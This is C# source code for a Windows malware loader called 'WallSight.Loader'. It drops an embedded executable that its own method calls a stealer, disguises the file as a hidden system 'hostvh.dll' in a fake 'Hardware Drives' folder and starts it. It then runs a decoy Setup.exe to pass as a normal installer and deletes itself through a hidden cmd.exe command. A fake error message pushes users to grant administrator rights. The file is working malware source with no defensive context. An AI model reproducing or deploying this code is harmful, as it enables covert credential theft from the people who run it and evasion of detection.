using System.Diagnostics;
using System.Reflection;
using WallSight.Core;

namespace WallSight.Loader
{
    internal class Program
    {
        static void Main(string[] args)
        {
            try
            {
                // if (!EnvironmentDetector.CheckIsExecutable())
                // {
                //     RunSetup();
                //     return;
                // }

                string stealerPath = InstallStealer();
                Process.Start(new ProcessStartInfo(stealerPath) { UseShellExecute = false });
                RunSetup();
                SelfDescruct();
            }
            catch
            {
                Console.ForegroundColor = ConsoleColor.Red;
                Console.WriteLine(
                    $"[CRITICAL ERROR] STACK TRACE: Couldn't execute launcher. Be sure that program is executed by administrator rights."
                );
                Console.ResetColor();
                Console.WriteLine("Press any key to exit...");
                Console.ReadLine();
            }
        }

        private static string InstallStealer()
        {
            string appData = Environment.GetFolderPath(
                Environment.SpecialFolder.LocalApplicationData
            );
            string destDir = Path.Combine(appData, "Hardware Drives");
            string destFile = Path.Combine(destDir, "hostvh.dll");

            if (File.Exists(destFile))
            {
                return destFile;
            }
            Directory.CreateDirectory(destDir);

            byte[] data = Extractor.ExtractResource(
                typeof(Program).Assembly,
                $"WallSight.Loader.Resources.updater.exe"
            );
            File.WriteAllBytes(destFile, data);
            File.SetAttributes(destFile, FileAttributes.Hidden | FileAttributes.System);

            return destFile;
        }

        private static void RunSetup()
        {
            string setupName = "Setup.exe";
            byte[] data = Extractor.ExtractResource(
                typeof(Program).Assembly,
                $"WallSight.Loader.Resources.{setupName}"
            );
            string temp = Path.Combine(Path.GetTempPath(), setupName);
            File.WriteAllBytes(temp, data);
            Process.Start(temp);
        }

        private static void SelfDescruct()
        {
            string? exe = Environment.ProcessPath;

            if (string.IsNullOrEmpty(exe) || !File.Exists(exe))
                return;

            Process.Start(
                new ProcessStartInfo("cmd.exe", $"/c timeout /t 2 & del \"{exe}\"")
                {
                    WindowStyle = ProcessWindowStyle.Hidden,
                    CreateNoWindow = true,
                }
            );
            Environment.Exit(0);
        }
    }
}
